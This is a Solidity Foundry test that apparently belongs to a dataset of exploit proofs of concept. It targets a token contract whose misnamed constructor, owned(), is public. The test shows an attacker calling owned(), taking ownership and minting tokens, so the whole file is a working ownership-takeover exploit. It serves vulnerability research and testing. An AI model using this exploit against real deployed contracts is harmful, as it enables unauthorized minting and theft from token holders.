// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x9b481067ef9773d52efd0fb5b665a5dc0c8e1a68
// Bug: Misnamed constructor: owned() is a plain public function, so anyone can call it and set the owner to msg.sender.
// Test: attacker calls owned(), becomes owner() and can then call onlyOwner mintToken().
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract ERCDDAToken_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("ERCDDAToken.sol:ERCDDAToken",abi.encode(uint256(1000),"D","D"));

    }

    function test_owned_attackerTakesOwnership() public {
        assertTrue(_a(abi.encodeWithSignature("owner()")) != attacker);
        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("mintToken(address,uint256)", address(0xBAD), 1000));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("owned()"));
        assertTrue(ok, "unprivileged call to owned succeeds");
        assertEq(_a(abi.encodeWithSignature("owner()")), attacker, "attacker is now owner");
        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("mintToken(address,uint256)", address(0xBAD), 1000));
        assertTrue(okAfter, "privileged call allowed after");
    }
}
